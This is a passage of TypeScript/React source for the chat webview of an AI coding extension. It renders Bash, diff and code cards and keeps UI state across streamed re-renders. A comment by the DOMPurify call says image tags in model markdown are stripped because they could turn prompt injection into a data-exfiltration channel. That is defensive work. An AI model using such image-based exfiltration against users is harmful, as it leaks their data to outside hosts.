          const runId = typeof data.runId === "string" ? escapeHtml(data.runId) : "";
          const clickableAttrs = runId
            ? ` data-run-id="${runId}" role="button" tabindex="0" title="Open full input/output in editor"`
            : "";
          const clickableClass = runId ? " bandit-run-card--clickable" : "";
          return (
            `<div class="bandit-run-card ${statusClass}${clickableClass}"${clickableAttrs}>` +
              `<div class="bandit-run-card__header">` +
                `<span class="bandit-run-card__icon">${data.isError ? "✕" : "❯"}</span>` +
                `<span class="bandit-run-card__label">Bash</span>` +
                (runId ? `<span class="bandit-run-card__open" aria-hidden="true">↗</span>` : "") +
              `</div>` +
              `<div class="bandit-run-card__row bandit-run-card__row--in">` +
                `<span class="bandit-run-card__tag">IN</span>` +
                `<code class="bandit-run-card__cmd">${cmd}</code>` +
              `</div>` +
              (data.out
                ? `<div class="bandit-run-card__row bandit-run-card__row--out">` +
                    `<span class="bandit-run-card__tag">OUT</span>` +
                    `<pre class="bandit-run-card__out"><code class="hljs language-bash">${outBody}${tail}</code></pre>` +
                  `</div>`
                : ``) +
            `</div>`
          );
        } catch {
          // Malformed payload — fall through to default rendering so the
          // user still sees SOMETHING rather than a blank card.
        }
      }
      // Diff card
      if (normalized === "diff") {
        let body: string;
        try {
          body = hljs.getLanguage("diff")
            ? hljs.highlight(raw, { language: "diff" }).value
            : escapeHtml(raw);
        } catch {
          body = escapeHtml(raw);
        }
        const rawLines = raw.split("\n").filter((l) => l.length > 0);
        // Prefer counts encoded in the fence info (extension knows the true
        // `+N −N` from the full-file diff); fall back to counting the lines
        // shown here, which only reflects what's in the compact preview.
        const pathMatch = /(?:^|\s)path=([^\s]+)/.exec(fullInfo);
        const plusMatch = /(?:^|\s)plus=(\d+)/.exec(fullInfo);
        const minusMatch = /(?:^|\s)minus=(\d+)/.exec(fullInfo);
        const relPath = pathMatch ? decodeURIComponent(pathMatch[1]) : "";
        const added = plusMatch
          ? Number(plusMatch[1])
          : rawLines.filter((l) => l.startsWith("+")).length;
        const removed = minusMatch
          ? Number(minusMatch[1])
          : rawLines.filter((l) => l.startsWith("-")).length;
        const openByDefault = rawLines.length <= 50;
        const title = relPath
          ? `<code class="bandit-diff-card__path">${escapeHtml(relPath)}</code>`
          : `<span class="bandit-diff-card__title">diff</span>`;
        // Stable cross-chunk key so the user's expand/collapse toggle
        // survives stream re-renders. See `diffOpenState` comment.
        const diffBodyForKey = raw.slice(0, 256);
        let bodyHash = 5381;
        for (let i = 0; i < diffBodyForKey.length; i++) {
          bodyHash = ((bodyHash << 5) + bodyHash + diffBodyForKey.charCodeAt(i)) | 0;
        }
        const diffKey = diffKeyFor(relPath, added, removed, (bodyHash >>> 0).toString(36));
        const userToggle = diffOpenState.get(diffKey);
        const isOpen = userToggle === undefined ? openByDefault : userToggle;
        return (
          `<details class="bandit-diff-card" data-diff-key="${escapeHtml(diffKey)}"${isOpen ? " open" : ""}>` +
          `<summary class="bandit-diff-card__summary">` +
            `<span class="bandit-diff-card__icon">⎔</span>` +
            title +
            `<span class="bandit-diff-card__stats">` +
              `<span class="bandit-diff-card__plus">+${added}</span>` +
              ` ` +
              `<span class="bandit-diff-card__minus">−${removed}</span>` +
            `</span>` +
          `</summary>` +
          `<pre><code class="hljs language-diff">${body}</code></pre>` +
          `</details>`
        );
      }
      // Non-diff fenced block — keep the existing toolbar + hljs body.
      // Skip if the body is empty/whitespace-only. Models occasionally emit
      // an opening fence with no content (e.g. they meant to embed code in
      // a table cell where fences don't work, leaving ` ```ts ` as orphan
      // markup elsewhere) — rendering it produces an empty card with a
      // language label and a Copy button, which looks broken. Suppressing
      // empty bodies removes the visual noise.
      if (!raw.trim()) {
        return "";
      }
      // Drop any `bandit-*` fence that fell through the structured
      // handlers above (bandit-subagent / bandit-reasoning / bandit-tl).
      // The host emits exactly those three; the structured renderers
      // own them. Anything else with a `bandit-` prefix landing in
      // the fallback is either:
      //   - a Gemma 4 / Qwen 3.6 hallucination of a host envelope
      //     (model saw `bandit-tl` in training transcripts and is
      //     parroting the shape — most common), or
      //   - a typo'd / mangled host fence (`bandit-reasoni`, etc.)
      // Either way it's never legitimate model output. Rendering it
      // as a labeled COPY-button panel makes the hallucination look
      // authoritative, which we just watched happen in a 5-subagent
      // run where each spawn produced a fake `bandit-tl` envelope
      // between the real subagent announcements. Drop silently.
      if (normalized && normalized.startsWith('bandit-')) {
        return "";
      }
      // ```markdown / ```md fences render as REAL markdown in the chat,
      // not a raw code panel (2026-06-13, Mark: code snippets and diffs
      // stay code blocks, but markdown should render directly). Models
      // asked to "show markdown of the repo" wrap the answer in a
      // ```markdown fence; in a markdown-rendering chat that should
      // display rendered, not as a COPY-button source panel. Nested
      // render is safe: the instance has html:false, so any raw HTML in
      // the body is escaped. Wrapped in a marker div so it's visually
      // distinguishable from the surrounding prose.
      if (normalized === "markdown" || normalized === "md") {
        const rendered = instance.render(raw);
        return `<div class="bandit-rendered-markdown">${rendered}</div>`;
      }
      const label = normalized || "text";
      const display = escapeHtml(label.toUpperCase());
      let body: string;
      if (normalized && hljs.getLanguage(normalized)) {
        try {
          body = hljs.highlight(raw, { language: normalized }).value;
        } catch {
          body = escapeHtml(raw);
        }
      } else {
        body = escapeHtml(raw);
      }
      const langClass = normalized ? `hljs language-${escapeHtml(label)}` : "hljs language-text";
      return `<div class="message-code-block" data-lang="${display}"><div class="message-code-toolbar"><span class="message-code-label">${display}</span><button type="button" class="message-code-copy" aria-label="Copy code">Copy</button></div><pre><code class="${langClass}">${body}</code></pre></div>`;
    };
    return instance;
  }, []);
  /**
   * Close any unbalanced markdown code fences before rendering. Small
   * local models stream partial ``` blocks as part of their thinking
   * preamble — if the iteration ends before the closing fence lands,
   * every activity marker that follows in the accumulated transcript
   * renders as escaped text inside the orphan <pre>. Appending a
   * synthetic closing fence lets the rest of the transcript render
   * as normal markdown again.
   */
  const balanceFences = useCallback((content: string): string => {
    if (!content) {return content;}
    const matches = content.match(/^```/gm);
    if (!matches) {return content;}
    if (matches.length % 2 === 0) {return content;}
    return content + (content.endsWith("\n") ? "" : "\n") + "```\n";
  }, []);
  const renderMarkdown = useCallback(
    (content: string) => {
      const html = markdown.render(balanceFences(content));
      // Upgrade `<code>⟳ some status…</code>` spans into an animated status
      // pill. Extension emits a single `` `⟳ pondering…` `` (backticked
      // inline code) at the tail of an in-flight assistant entry. We
      // went emphasis → code-span because markdown-it's flanking logic
      // refused to italicize `*⟳ ... 23s*` ( );
      // backticks have no flanking rules and always render as <code>.
      // CLI renders this as plain inline code, which is fine.
      // The pill leads with the Bandit mark (the ninja: eyes glancing while
      // the model thinks, visor sweeping while a tool runs, blinking while
      // text streams) and ends the phrase with bouncing dots. We tried
      // rotating the `⟳` glyph itself, but U+27F3 is not radially symmetric
      // and fonts differ — it wobbled. agent-ui builds the markup: each
      // character in its own span so the accent "wave" travels across the
      // phrase (the stagger is `:nth-child` CSS — DOMPurify strips inline
      // `style`, so no inline delays), the whole line one aria-labelled
      // status region with the phrase aria-hidden.
      const withSpinner = html.replace(
        /<code>⟳\s*([^<]+)<\/code>/g,
        (_m: string, phrase: string) => banditStatusLineHtml(phrase)
      );
      // Clean up orphan markdown fence markers inside table cells. Models
      // (notably gpt-oss:120b 2026-04-26) sometimes try to embed code in a
      // table cell using ``` fences — but markdown-it doesn't process
      // fences inside `<td>`, so the literal ` ```ts ` and trailing ``` `
      // markers leak into the rendered HTML as plain text. Strip them
      // inside cells only; fences elsewhere are rendered by the
      // highlighter and must be left alone.
      const withoutOrphanFences = withSpinner.replace(
        /(<t[dh][^>]*>)([\s\S]*?)(<\/t[dh]>)/g,
        (_match, open: string, inner: string, close: string) => {
          const cleaned = inner
            // Opening fence with optional language: ```ts, ```js, ```...
            .replace(/```[a-zA-Z0-9_-]*\s*(?:<br\s*\/?\s*>|\n)?/g, '')
            // Stray closing fence
            .replace(/```/g, '');
          return open + cleaned + close;
        }
      );
      // tag workspace-relative anchor links so the click
      // handler can route them through the extension's openContextFile
      // bridge instead of letting the webview default to env.openExternal
      // (which opens BANDIT.md / src/foo.ts in the system browser as
      // if it were a URL — ). A link counts as
      // workspace-relative when: no protocol scheme, no leading `#`
      // (in-page anchor), not mailto, doesn't already have a `data-
      // workspace-link` attribute. We add the attribute carrying the
      // raw href so the click handler can resolve it against the
      // workspace root on the extension side.
      const withLocalLinks = withoutOrphanFences.replace(
        /<a\s+([^>]*?)href="([^"]+)"([^>]*)>/gi,
        (match, before: string, href: string, after: string) => {
          const trimmed = href.trim();
          if (!trimmed) {return match;}
          if (/^[a-z][a-z0-9+.-]*:/i.test(trimmed)) {return match;}  // any scheme (http, mailto, file, etc.)
          if (trimmed.startsWith('#')) {return match;}  // in-page anchor
          if (trimmed.startsWith('//')) {return match;} // protocol-relative
          if (/data-workspace-link\s*=/.test(`${before}${after}`)) {return match;}
          // Strip leading ./ and trailing line-anchor (#L42 etc.) to
          // get the bare workspace path for the bridge.
          const cleaned = trimmed.replace(/^\.\//, '').replace(/#L\d+(-L?\d+)?$/, '');
          return `<a ${before}href="${href}" data-workspace-link="${cleaned}"${after}>`;
        }
      );
      // FORBID_TAGS strips remote-loading tags from model-authored markdown —
      // an <img> here is a silent GET that turns prompt injection into an
      // exfil channel. See REMOTE_CONTENT_TAGS for the full rationale.
      return DOMPurify.sanitize(withLocalLinks, {
        ADD_ATTR: ['aria-hidden', 'data-workspace-link'],
        FORBID_TAGS: REMOTE_CONTENT_TAGS
      });
    },
    [markdown, balanceFences]
  );
  const agentSummaryEntries = useMemo(
    () => buildAgentSummaryEntries(conversationEntries),
    [conversationEntries]
  );
  const latestSummaryEntry = agentSummaryEntries.length
    ? agentSummaryEntries[agentSummaryEntries.length - 1]
    : null;
  const isAgentRunActive = mode === "agent" && busy;
  const liveStepEntries = isAgentRunActive ? displayedLiveUpdates : [];
  const isChatStreaming = busy;
  // While streaming, the active assistant message is the LAST one in
  // the conversation. Hide its speaker pill until the stream closes —
  // listening to a half-baked response is jarring, and the button
  // reappears the moment `busy` flips false.
  const streamingAssistantMessageId = (() => {
    if (!isChatStreaming) {return null;}
    for (let i = messages.length - 1; i >= 0; i--) {
      const m = messages[i];
      if (m.role === "assistant" && m.id) {return m.id;}
    }
    return null;
  })();
  // Preserve ids regardless of feedback-prompt state — we used to
  // wipe assistant ids when feedbackPromptEnabled was false thinking
  // that suppressed the thumbs-up/down buttons. It did, but it also
  // killed the Listen button (which gates on `onSpeak && message.id`)
  // AND broke auto-speak playback routing (the `playAudio` message
  // correlates audio to a message by id). ChatMessage already gates
  // feedback UI on its own `showFeedbackButtons` prop (default false),
  // so this id strip was redundant double-protection with real costs.
  const conversationWindow = useMemo(() => {
    if (showFullConversation || messages.length <= CHAT_RENDER_WINDOW_SIZE) {
      return { messages, hiddenCount: 0 };
    }
    return {
      messages: messages.slice(-CHAT_RENDER_WINDOW_SIZE),
      hiddenCount: messages.length - CHAT_RENDER_WINDOW_SIZE
    };
  }, [messages, showFullConversation]);
  const conversationMessages = conversationWindow.messages;

  const activeTaskGoal = useMemo<AgentGoal | null>(() => {
    if (!rawPlan) {
      return null;
    }

    const timestamp = Date.now();
    const baseGoal = rawPlan.goals?.length ? rawPlan.goals[0] : undefined;
    const fallbackTitle = stripTurnTokens(rawPlan.goal) || "Agent goal";
    const fallbackGoalId = baseGoal?.id ?? "plan-goal";
    const sourceTasks: AgentTask[] =
      baseGoal?.tasks?.length
        ? baseGoal.tasks
        : rawPlan.tasks?.length
          ? rawPlan.tasks
          : rawPlan.steps.map((step, index) => ({
              id: step.id ?? `step-${index + 1}`,
              title: stripTurnTokens(step.title) || step.command || `Task ${index + 1}`,
              description: stripTurnTokens(step.details ?? ""),
              status: "pending",
              goalId: fallbackGoalId,
              files: step.targetFile ? [step.targetFile] : undefined,
              metadata: {
                stepId: step.id,
                command: step.command,
                targetFile: step.targetFile
              }
            }));

    if (!sourceTasks.length) {
      return {
        id: fallbackGoalId,
        title: baseGoal?.title ?? fallbackTitle,
        summary: baseGoal?.summary ?? fallbackTitle,
        tasks: [],
        createdAt: baseGoal?.createdAt ?? timestamp,
        updatedAt: timestamp
      };
    }

    const enhancedTasks = sourceTasks.map((task, index) => {
      const fallbackStepId = rawPlan.steps[index]?.id;
      const stepId = readTaskMetadataString(task, "stepId") ?? fallbackStepId;
      const update = stepId ? planUpdates[stepId] : undefined;
      const status = mapPlanUpdateStateToTaskStatus(update?.state, task.status ?? "pending");
      const description = stripTurnTokens(update?.summary ?? task.description ?? "");
      const metadataFile = readTaskMetadataString(task, "targetFile");
      const files =
        task.files?.length && task.files.some(Boolean)
          ? task.files
          : metadataFile
            ? [metadataFile]
            : undefined;
      return {
        ...task,
        goalId: task.goalId ?? fallbackGoalId,
        status,
        description: description || undefined,
        files
      };
    });

    return {
      id: fallbackGoalId,
      title: baseGoal?.title ?? fallbackTitle,
      summary: baseGoal?.summary ?? fallbackTitle,
      tasks: enhancedTasks,
      createdAt: baseGoal?.createdAt ?? timestamp,
      updatedAt: timestamp
    };
  }, [rawPlan, planUpdates]);

  const storedDiffEntryList = useMemo(
    () => Object.values(persistedDiffEntries),
    [persistedDiffEntries]
  );

  const liveDiffEntryList = useMemo(() => Object.values(liveDiffEntries), [liveDiffEntries]);

  const prioritizedLiveDiffEntries = useMemo(
    () => sortEntriesByCandidates(liveDiffEntryList, candidatePriorities),
    [candidatePriorities, liveDiffEntryList]
  );

  const taskStats = useMemo(() => {
    if (!activeTaskGoal?.tasks.length) {
      return null;
    }
    const total = activeTaskGoal.tasks.length;
    const completed = activeTaskGoal.tasks.filter((task) => task.status === "completed").length;
    const percent = total === 0 ? 0 : Math.round((completed / total) * 100);
    return { total, completed, percent };
  }, [activeTaskGoal]);

  const activePlanRun = useMemo(
    () => findActivePlanRun(planHistory, activePlanRunId),
    [planHistory, activePlanRunId]
  );

  const summaryFiles = latestSummaryEntry?.data?.files ?? [];
  const summaryChangeEntries = useMemo<CompletedChangeEntry[]>(() => {
    if (!summaryFiles.length) {
      return [];
    }
    return summaryFiles.map((file) => ({
      path: file.path,
      diffText: file.diff ?? "",
      added: file.summary?.added,
      removed: file.summary?.removed
    }));
  }, [summaryFiles]);

  const archivedChangeEntries = useMemo<CompletedChangeEntry[]>(() => {
    if (summaryChangeEntries.length > 0) {
      return summaryChangeEntries;
    }
    return storedDiffEntryList;
  }, [storedDiffEntryList, summaryChangeEntries]);

  const prioritizedArchivedEntries = useMemo(
    () => sortEntriesByCandidates(archivedChangeEntries, candidatePriorities),
    [archivedChangeEntries, candidatePriorities]
  );

  const changeFileEntries = useMemo<CompletedChangeEntry[]>(() => {
    if (prioritizedLiveDiffEntries.length > 0) {
      return prioritizedLiveDiffEntries;
    }
    return prioritizedArchivedEntries;
  }, [prioritizedArchivedEntries, prioritizedLiveDiffEntries]);

  const liveDiffCount = liveDiffEntryList.length;
  const allowPinnedChanges = liveDiffCount > 0 && canUndoAgentChange;
  const showPinnedTasks = Boolean(taskStats && activeTaskGoal?.tasks.length && !taskPanelExpanded);
  const showPinnedWidgets = showPinnedTasks;
  const showHistoricalPanel = archivedChangeEntries.length > 0 && !allowPinnedChanges;

  const calculateTotals = useCallback((entries: CompletedChangeEntry[]) => {
    return entries.reduce(
      (acc, entry) => {
        if (typeof entry.added === "number") {
          acc.added += entry.added;
        }
        if (typeof entry.removed === "number") {
          acc.removed += entry.removed;
        }
        return acc;
      },
      { added: 0, removed: 0 }
    );
  }, []);

  const liveTotals = useMemo(() => calculateTotals(liveDiffEntryList), [calculateTotals, liveDiffEntryList]);
  const historicalTotals = useMemo(
    () => calculateTotals(archivedChangeEntries),
    [calculateTotals, archivedChangeEntries]
  );

  const liveDiffCountRef = useRef(0);
  useEffect(() => {
    if (!allowPinnedChanges) {
      setChangesExpanded(false);
    } else if (liveDiffCountRef.current !== liveDiffCount) {
      setChangesExpanded(false);
    }
    liveDiffCountRef.current = liveDiffCount;
  }, [allowPinnedChanges, liveDiffCount]);

  useEffect(() => {
    if (!showHistoricalPanel) {
      setHistoricalExpanded(false);
    }
  }, [showHistoricalPanel]);

  useEffect(() => {
    if (!isAgentRunActive) {
      setTaskPanelExpanded(false);
      setChangesExpanded(false);
    }
  }, [isAgentRunActive]);

  const composerDisabled = requireKey;

  useEffect(() => {
    providerContextRef.current = {
      provider: providerKind === "ollama" ? "Ollama" : "Bandit AI",
      model: providerKind === "ollama" ? ollamaModelName : banditModelName
    };
  }, [providerKind, banditModelName, ollamaModelName]);

  useEffect(() => {
    if (conversationIdRef.current !== currentConversationId) {
      conversationIdRef.current = currentConversationId;
      setContextFiles([]);
      setImageAttachments([]);
      setIsAutoScroll(true);
      setShowFullConversation(false);
      // Live-diff clear on conversation change is handled by
      // useLiveDiffEntries' own effect (re-seeds from storage iff
      // the new conversation's undo window is still open).
    }
  }, [currentConversationId]);
  useEffect(() => {
    const handleCopyClick = (event: MouseEvent) => {
      const button = (event.target as HTMLElement).closest<HTMLButtonElement>(".message-code-copy");
      if (!button) {
        return;
      }
      const codeElement = button.closest(".message-code-block")?.querySelector("code");
      const text = codeElement?.textContent ?? "";
      if (!text) {
        return;
      }
      const resetTimers = codeCopyResetTimers.current;
      const clearExistingTimer = (): void => {
        const timerId = resetTimers.get(button);
        if (timerId) {
          window.clearTimeout(timerId);
          resetTimers.delete(button);
        }
      };
      const resetLabel = (): void => {
        clearExistingTimer();
        button.classList.remove("is-copied");
        button.textContent = button.dataset.label ?? "Copy";
      };
      const writeToClipboard = async (): Promise<void> => {
        try {
          await navigator.clipboard.writeText(text);
        } catch {
          const textarea = document.createElement("textarea");
          textarea.value = text;
          textarea.style.position = "fixed";
          textarea.style.opacity = "0";
          document.body.appendChild(textarea);
          textarea.focus();
          textarea.select();
          try {
            document.execCommand("copy");
          } catch {
            // ignore clipboard failure
          }
          document.body.removeChild(textarea);
        }
      };
      writeToClipboard().then(() => {
        if (!button.dataset.label) {
          button.dataset.label = button.textContent ?? "Copy";
        }
        button.classList.add("is-copied");
        button.textContent = "Copied";
        clearExistingTimer();
        const timeoutId = window.setTimeout(resetLabel, 1500);
        resetTimers.set(button, timeoutId);
      });
    };
    document.addEventListener("click", handleCopyClick);

    // Tool-card click-through. Chat renders bandit-run and bandit-tl
    // rows with `data-run-id` when a runId is available — clicking one
    // (or hitting Enter/Space when focused) asks the extension host to
    // pop the full IN/OUT into a new editor tab. Uses delegated
    // listeners on document so the handler survives every re-render
    // of the dangerouslySetInnerHTML markdown output.
    const handleToolCardActivate = (event: MouseEvent | KeyboardEvent) => {
      if (event.type === "keydown") {
        const keyEvent = event as KeyboardEvent;
        if (keyEvent.key !== "Enter" && keyEvent.key !== " ") {return;}
      }
      const target = event.target as HTMLElement | null;
      if (!target) {return;}
      const card = target.closest<HTMLElement>("[data-run-id]");
      if (!card) {return;}
      const runId = card.dataset.runId;
      if (!runId) {return;}
      event.preventDefault();
      event.stopPropagation();
      vscode.postMessage({ type: "openToolDetail", runId });
    };
    document.addEventListener("click", handleToolCardActivate);
    document.addEventListener("keydown", handleToolCardActivate);

    // Subagent card open-state persistence. The intent — the
    // renderMarkdown code reads `subagentOpenState` to decide whether
    // to add the `open` attribute to a freshly-rendered `<details>`,
    // so a card the user expanded mid-run stays expanded across the
    // dangerouslySetInnerHTML re-renders that fire on every stream
    // chunk.
    //
    // fix: previously listened for the `toggle` event, which
    // is dispatched ASYNC (next tick) by the browser. With markdown
    // re-rendering on every chunk, the `<details>` element was being
    // replaced between the user's click and the toggle event firing —
    // so `subagentOpenState` never saw the new value and the next
    // render restored the wrong (collapsed) state. Listening for
    // `click` on `<summary>` is synchronous: we capture the user's
    // intent before any DOM swap happens, save the FUTURE state
    // (`!details.open`), and the next render correctly restores it.
    const handleSubagentSummaryClick = (event: MouseEvent) => {
      const target = event.target as HTMLElement | null;
      if (!target) {return;}
      const summary = target.closest<HTMLElement>("summary");
      if (!summary) {return;}
      const details = summary.closest<HTMLDetailsElement>("details.bandit-subagent-card[data-subagent-key]");
      if (!details) {return;}
      const key = details.dataset.subagentKey;
      if (!key) {return;}
      // The browser will toggle `open` AFTER this click handler returns;
      // we record the post-click state so the map is correct before any
      // re-render rebuilds the DOM.
      subagentOpenState.set(key, !details.open);
    };
    document.addEventListener("click", handleSubagentSummaryClick);

    // Diff card open-state persistence — same pattern. Without this,
    // every stream chunk re-renders the markdown and the user's
    // expand/collapse toggle on a diff card resets to the
    // `openByDefault` value (true for <=50-line diffs, false otherwise).
    const handleDiffSummaryClick = (event: MouseEvent) => {
      const target = event.target as HTMLElement | null;
      if (!target) {return;}
      const summary = target.closest<HTMLElement>("summary");
      if (!summary) {return;}
      const details = summary.closest<HTMLDetailsElement>("details.bandit-diff-card[data-diff-key]");
      if (!details) {return;}
      const key = details.dataset.diffKey;
      if (!key) {return;}
      diffOpenState.set(key, !details.open);
    };
    document.addEventListener("click", handleDiffSummaryClick);

    // Reasoning fence open-state persistence — same pattern. The
    // `bandit-reasoning` <details> renders CLOSED by default; once the
    // user expands one, this handler records the choice so the next
    // stream chunk doesn't collapse it back.
    const handleReasoningSummaryClick = (event: MouseEvent) => {
      const target = event.target as HTMLElement | null;
      if (!target) {return;}
      const summary = target.closest<HTMLElement>("summary");
      if (!summary) {return;}
      const details = summary.closest<HTMLDetailsElement>("details.bandit-reasoning[data-reasoning-key]");
      if (!details) {return;}
      const key = details.dataset.reasoningKey;
      if (!key) {return;}
      reasoningOpenState.set(key, !details.open);
    };
    document.addEventListener("click", handleReasoningSummaryClick);

    // workspace-relative link click handler. The markdown
    // renderer tags local-looking anchors with `data-workspace-link`
    // (see renderMarkdown). Without this interceptor those links go
    // through the webview's default open-link policy which routes to
    // env.openExternal — so clicking `BANDIT.md` in chat opens it in
    // the system browser. Intercept here and forward the path to the
    // extension's openContextFile bridge so VS Code opens it in a
    // tab. Same delegation pattern as the other handlers in this
    // effect — survives every dangerouslySetInnerHTML re-render.
    const handleWorkspaceLinkClick = (event: MouseEvent) => {
      const target = event.target as HTMLElement | null;
      if (!target) {return;}
      const anchor = target.closest<HTMLAnchorElement>("a[data-workspace-link]");
      if (!anchor) {return;}
      const path = anchor.dataset.workspaceLink;
      if (!path) {return;}
      event.preventDefault();
      event.stopPropagation();
      vscode.postMessage({ type: "openContextFile", path });
    };
    document.addEventListener("click", handleWorkspaceLinkClick);

    // Click-to-load for remote images in model markdown (util/remoteImages).
    const uninstallRemoteImages = installRemoteImageLoader((msg) => vscode.postMessage(msg));

    // capture scrollTop on the card's synopsis `<pre>`. Same
    // pattern as the open-state listener above: capture-phase scroll on
    // document so the handler reaches descendants without waiting for
    // bubbling (`scroll` does NOT bubble), and so it survives every
    // markdown re-render. Saves into `subagentScrollState` keyed by the
    // closest card's `data-subagent-key` so the restore step (in a
    // companion useLayoutEffect below) can find it.
    const handleSubagentSynopsisScroll = (event: Event) => {
      const target = event.target as HTMLElement | null;
      if (!target) {return;}
      // Only care about scrolls inside a subagent synopsis.
      const pre = target.closest?.<HTMLElement>(".bandit-subagent-card__result pre");
      if (!pre) {return;}
      const card = pre.closest<HTMLElement>(".bandit-subagent-card[data-subagent-key]");
      if (!card) {return;}
      const key = card.dataset.subagentKey;
      if (!key) {return;}
      subagentScrollState.set(key, pre.scrollTop);
    };
    document.addEventListener("scroll", handleSubagentSynopsisScroll, true);

    return () => {
      document.removeEventListener("click", handleCopyClick);
      document.removeEventListener("click", handleToolCardActivate);
      document.removeEventListener("keydown", handleToolCardActivate);
      document.removeEventListener("click", handleSubagentSummaryClick);
      document.removeEventListener("click", handleDiffSummaryClick);
      document.removeEventListener("click", handleReasoningSummaryClick);
      document.removeEventListener("click", handleWorkspaceLinkClick);
      uninstallRemoteImages();
      document.removeEventListener("scroll", handleSubagentSynopsisScroll, true);
      codeCopyResetTimers.current.forEach((timerId) => window.clearTimeout(timerId));
      codeCopyResetTimers.current.clear();
    };
  }, []);

  // restore subagent synopsis scrollTop after every chat
  // re-render. The chat content (driven by `conversationEntries`) is
  // committed via `dangerouslySetInnerHTML`, so any scrollTop on the
  // card's inner `<pre>` is reset to 0 on each chunk. useLayoutEffect
  // runs synchronously after the DOM commit but before the browser
  // paints — restoring scrollTop here means the user never sees the
  // jump-to-top flash.
  useLayoutEffect(() => {
    if (subagentScrollState.size === 0) {return;}
    document.querySelectorAll<HTMLElement>(".bandit-subagent-card[data-subagent-key]").forEach((card) => {
      const key = card.dataset.subagentKey;
      if (!key) {return;}
      const saved = subagentScrollState.get(key);
      if (saved == null) {return;}
      const pre = card.querySelector<HTMLElement>(".bandit-subagent-card__result pre");
      if (!pre) {return;}
      // Only restore if the user had actually scrolled away from the
      // top — otherwise leave it alone so newly-rendered cards open at
      // their natural position.
      if (saved > 0) {pre.scrollTop = saved;}
    });
  }, [conversationEntries]);

  useEffect(() => {
    const node = chatFeedRef.current;
    if (!node) {
      return;
    }
    // Direction-aware auto-scroll. Rules:
    // 1. Programmatic scrolls (the effect below) update our tracking
    //    position but never change isAutoScroll.
    // 2. ANY user scroll UP (current scrollTop < last tracked scrollTop)
    //    disables auto-scroll — the user wants to read history, don't
    //    fight them mid-answer.
    // 3. A user scroll INTO the bottom band (within 200px of the
    //    scroll bottom) re-enables auto-scroll. 200px is roughly a
    //    couple of visible lines + the input bar — enough room that
    //    you don't have to land pixel-perfect at the absolute bottom
    //    to re-stick, but not so wide that an unfinished scroll up
    //    accidentally re-enables it.
    // 4. Programmatic scrolls (auto-scroll-to-bottom) re-prime
    //    lastScrollTopRef so the next user scroll has the correct
    //    baseline for the direction check.
    const handleScroll = () => {
      const node2 = chatFeedRef.current;
      if (!node2) {return;}
      if (programmaticScrollRef.current) {
        programmaticScrollRef.current = false;
        lastScrollTopRef.current = node2.scrollTop;
        return;
      }
      const prev = lastScrollTopRef.current;
      const curr = node2.scrollTop;
      const nearBottom = curr + node2.clientHeight >= node2.scrollHeight - 200;
      if (curr < prev && !nearBottom) {
        // User scrolled up; disengage.
        setIsAutoScroll(false);
      } else if (nearBottom) {
        // User scrolled back into the bottom band; re-stick.
        setIsAutoScroll(true);
      }
      lastScrollTopRef.current = curr;
    };
    node.addEventListener("scroll", handleScroll);
    lastScrollTopRef.current = node.scrollTop;
    return () => node.removeEventListener("scroll", handleScroll);
  }, []);

  useEffect(() => {
    const node = chatFeedRef.current;
    if (!node || !isAutoScroll) {
      return;
    }
    programmaticScrollRef.current = true;
    node.scrollTop = node.scrollHeight;
  }, [messages, displayedLiveUpdates, isAutoScroll]);

  useEffect(() => {
    if (hasStoredApiKey && !requireKey && apiKeyDraft === "") {
      setMaskStoredKey(true);
    } else if ((!hasStoredApiKey || requireKey) && maskStoredKey) {
      setMaskStoredKey(false);
    }
  }, [hasStoredApiKey, requireKey, apiKeyDraft, maskStoredKey]);

  useEffect(() => {
    if (mode !== "agent") {
      setDisplayedLiveUpdates([]);
      setLiveQueue([]);
      return;
    }
    if (liveQueue.length > 0) {
      return;
    }
    const nextEntry = liveUpdates[displayedLiveUpdates.length];
    if (nextEntry) {
      setLiveQueue([nextEntry]);
    }
  }, [liveUpdates, mode, displayedLiveUpdates.length, liveQueue.length]);

  useEffect(() => {
    if (mode !== "agent" || !liveQueue.length) {
      return;
    }
    const [nextEntry] = liveQueue;
    if (!nextEntry) {
      return;
    }
    const timer = window.setTimeout(() => {
      setDisplayedLiveUpdates((prev) => [...prev, nextEntry]);
      setLiveQueue((prev) => prev.slice(1));
    }, LIVE_UPDATE_INTERVAL_MS);
    return () => window.clearTimeout(timer);
  }, [liveQueue, mode]);

  useEffect(() => {
    if (mode !== "agent" || displayedLiveUpdates.length === 0) {
      return;
    }
    setDisplayedLiveUpdates((previous) => {
      if (previous.length === 0) {
        return previous;
      }
      const latestEntries = new Map(liveUpdates.map((entry) => [entry.id, entry]));
      let changed = false;
      const merged = previous.map((entry) => {
        const replacement = latestEntries.get(entry.id);
        if (replacement && replacement !== entry) {
          changed = true;
          return replacement;
        }
        return entry;
      });
      return changed ? merged : previous;
    });
  }, [liveUpdates, mode, displayedLiveUpdates.length]);

  useEffect(() => {
    const wasBusy = lastBusyRef.current;
    if (!wasBusy && busy && mode === "agent") {
      setDisplayedLiveUpdates([]);
      setLiveQueue([]);
      clearLiveDiffEntries();
    }
    if (wasBusy && !busy) {
      setLiveQueue([]);
      if (mode === "agent") {
        window.setTimeout(() => setDisplayedLiveUpdates([]), 600);
      }
    }
    lastBusyRef.current = busy;
  }, [busy, mode, clearLiveDiffEntries]);

  // Read through a ref: with composerValue as a dependency, every keystroke
  // re-created this handler, which re-ran the message-listener effect below
  // and posted a fresh requestState (a full host state sync) per keystroke.
  const composerValueRef = useRef(composerValue);
  composerValueRef.current = composerValue;
  const handleStateMessage = useCallback((state: WebviewState) => {
    applyConversationStateSnapshot(state);
    if (state.presetPrompt && state.presetPrompt !== composerValueRef.current && !state.isBusy) {
      setComposerValue(state.presetPrompt);
    }
    applyAccountSnapshot(state, {
      setRequireKey,
      setHasApiKey,
      setAccountProfile,
      setAccountProfileStatus,
      setAccountProfileError,
      setHasStoredApiKey,
      setHasTavilyKey,
      setExtensionVersion
    });
    applyHistorySnapshot(state, {
      setHistory,
      setShowHistory,
      setHasArchivedConversations,
      setCurrentConversationName,
      setCanUndoAgentChange
    });
    applyProviderStateSnapshot(state);
    applyViewSnapshot(state, { setActiveView, setPlanUnread });
    applyPreferencesSnapshot(state, {
      setPlanArtifactsEnabled,
      setFeedbackPromptEnabled,
      setToolUseEnabled,
      setCreateBranchBeforeRun,
      setAutoApproveEdits,
      setPermissionMode,
      setPermissionMaxMode,
      setAutoContextEnabled,
      setDeveloperMode,
      setSkipValidationInDev
    });
    applyVoiceSnapshot(state, {
      setVoiceMicEnabled,
      setVoiceAutoSpeakPref,
      setVoiceMicPref,
      setVoiceProviderSettings
    });
